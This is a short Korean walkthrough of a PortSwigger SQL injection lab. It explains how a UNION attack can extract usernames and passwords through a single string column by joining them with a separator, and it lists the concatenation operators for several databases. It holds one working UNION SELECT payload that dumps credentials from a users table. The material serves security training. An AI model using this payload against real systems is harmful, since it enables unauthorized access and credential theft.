# UNION 공격: 한 컬럼에 여러 값 담기

- 원문: [Lab](https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-multiple-values-in-single-column)
- 주제: SQL injection · 난이도: 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수는 인스턴스마다 다를 수 있으니 직접 확인하며 값을 맞추세요.

## 목표

사용 가능한 문자열 컬럼이 하나뿐일 때 username과 password를 함께 뽑는다.

## 풀이

컬럼은 2개지만 문자열을 출력할 수 있는 건 두 번째 하나뿐이다. 구분자로 이어 붙인다.

```
' UNION SELECT NULL, username || '~' || password FROM users--
```

결과가 `administrator~s3cr3t` 형태로 한 칸에 나온다.

## 포인트

- 문자열 결합: Oracle/PostgreSQL `||`, MySQL `CONCAT()`, MSSQL `+`.
- 구분자(`~`)는 username/password 경계를 눈으로 구분하기 위함.
